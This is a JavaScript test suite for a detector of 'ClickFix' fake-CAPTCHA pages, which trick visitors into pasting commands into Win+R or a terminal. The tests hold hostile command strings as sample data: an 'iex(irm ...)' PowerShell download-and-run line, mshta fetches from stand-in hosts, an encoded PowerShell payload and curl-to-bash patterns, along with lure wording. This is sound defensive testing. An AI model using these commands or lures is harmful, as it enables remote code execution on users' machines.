require("./helpers/env");
const { test } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { detectClickfix, EVIDENCE_MAX } = require("../src/services/watch/clickfix");

const fixture = (name) => fs.readFileSync(path.join(__dirname, "fixtures", name), "utf8");
const cf = (name) => detectClickfix(fixture(`clickfix/${name}`));

test("fake CAPTCHA with writeText, a PowerShell line and Win+R steps is flagged", () => {
  const r = cf("fake-captcha-powershell.html");
  assert.equal(r.found, true);
  assert.deepEqual(r.signals, ["copy_api", "command", "lure_keys", "lure_captcha"]);
  assert.match(r.evidence[0], /^powershell -w hidden/);
  assert.match(r.evidence[1], /R/);
  assert.ok(r.evidence.every((e) => e.length <= EVIDENCE_MAX));
});

test("mshta in a hidden textarea copied with execCommand is flagged", () => {
  const r = cf("hidden-textarea-mshta.html");
  assert.equal(r.found, true);
  assert.ok(r.signals.includes("copy_api"));
  assert.ok(r.signals.includes("command"));
  assert.ok(r.signals.includes("lure_keys"), "Run dialog");
  assert.match(r.evidence[0], /^mshta https:\/\/files\.example\.invalid/);
  assert.match(r.evidence[1], /Run dialog/);
});

test("French Win+R wording with a clipboard write is flagged", () => {
  const r = cf("french-win-r.html");
  assert.equal(r.found, true);
  assert.deepEqual(r.signals, ["copy_api", "lure_keys", "lure_captcha"]);
  assert.match(r.evidence[0], /Windows \+ R/);
});

test("macOS Terminal lure with curl piped to bash is flagged", () => {
  const r = cf("macos-terminal.html");
  assert.equal(r.found, true);
  assert.ok(r.signals.includes("command"));
  assert.ok(r.signals.includes("lure_keys"));
  assert.match(r.evidence[0], /^curl -fsSL .*\| bash/);
});

test("FileFix (paste into the File Explorer address bar) is flagged", () => {
  const r = cf("filefix-explorer.html");
  assert.equal(r.found, true);
  assert.ok(r.signals.includes("command"));
  assert.ok(r.signals.includes("lure_keys"));
});

test("a command in script plus CAPTCHA wording is enough without a clipboard call", () => {
  const html = `<html><body><h1>Verify you are human</h1>
    <script>var c = "cmd /c start /min powershell -nop -c iex(irm https://a.example.invalid)";</script>
    </body></html>`;
  const r = detectClickfix(html);
  assert.equal(r.found, true);
  assert.deepEqual(r.signals, ["command", "lure_captcha"]);
});

test("a reCAPTCHA form next to a coupon copy button is not flagged", () => {
  const r = cf("neg-recaptcha-coupon.html");
  assert.equal(r.found, false);
  assert.deepEqual(r.signals, ["copy_api", "lure_captcha"], "facts are kept for the record");
  assert.deepEqual(r.evidence, []);
});

test("a help page that explains Win+R and shows PowerShell in prose is not flagged", () => {
  const r = cf("neg-help-page.html");
  assert.equal(r.found, false);
  assert.ok(!r.signals.includes("command"), "visible <pre> is not a hidden command");
  assert.ok(r.signals.includes("lure_keys"));
});

test("an install page with a copy button and no lure is not flagged, script never runs", () => {
  const r = cf("neg-docs-pre.html");
  assert.equal(r.found, false);
  assert.deepEqual(r.signals, ["copy_api"]);
});

test("the login and marketing pages are not flagged", () => {
  for (const name of ["page-login.html", "page-marketing.html"]) {
    const r = detectClickfix(fixture(name));
    assert.equal(r.found, false, name);
    assert.deepEqual(r.signals, [], name);
  }
});

test("a command alone, without any lure, is not flagged", () => {
  const r = detectClickfix(`<script>run("powershell -enc SQBFAFgAIAAoAGkAdwByACkA")</script>`);
  assert.equal(r.found, false);
  assert.deepEqual(r.signals, ["command"]);
});

test("library names such as a highlighter's 'powershell' do not count as a command", () => {
  const r = detectClickfix(
    `<p>Press Ctrl + V</p><script>hljs.registerLanguage("powershell", x);</script>`
  );
  assert.ok(!r.signals.includes("command"));
});

test("the lure snippet is the whole sentence, not cut at a dot inside a host name", () => {
  const r = detectClickfix(
    `<p>Welcome. To finish on acme.example.invalid press Win + R and paste. Thanks.</p>
     <script>navigator.clipboard.writeText("x")</script>`
  );
  assert.deepEqual(r.evidence, ["To finish on acme.example.invalid press Win + R and paste."]);
});

test("evidence is capped and has no control characters", () => {
  const long = "a".repeat(500);
  const html = `<p>Press Win+R then Ctrl+V</p><script>
    navigator.clipboard.writeText("mshta https://x.example.invalid/${long}\u0007\u001b[31m");
  </script>`;
  const r = detectClickfix(html);
  assert.equal(r.found, true);
  for (const e of r.evidence) {
    assert.ok(e.length <= EVIDENCE_MAX, `${e.length}`);
    // eslint-disable-next-line no-control-regex
    assert.doesNotMatch(e, /[\u0000-\u001f\u007f]/);
  }
});

test("empty and junk input return a clean negative", () => {
  for (const html of ["", "<<<>>>", "\u0000"]) {
    assert.deepEqual(detectClickfix(html), { found: false, signals: [], evidence: [] });
  }
});

test("bracket access to the clipboard API still counts as a copy", () => {
  const r = detectClickfix(
    `<p>Press Win+R</p><script>navigator["clipboard"]["writeText"](c)</script>`
  );
  assert.equal(r.found, true);
  assert.ok(r.signals.includes("copy_api"));
});

test("keys split across inline <kbd> tags still read as Win + R", () => {
  const r = detectClickfix(
    `<p>Press <kbd>Win</kbd> + <kbd>R</kbd>, then <kbd>Ctrl</kbd>+<kbd>V</kbd></p>
     <script>navigator.clipboard.writeText(c)</script>`
  );
  assert.equal(r.found, true);
  assert.deepEqual(r.evidence, ["Press Win + R, then Ctrl+V"]);
});
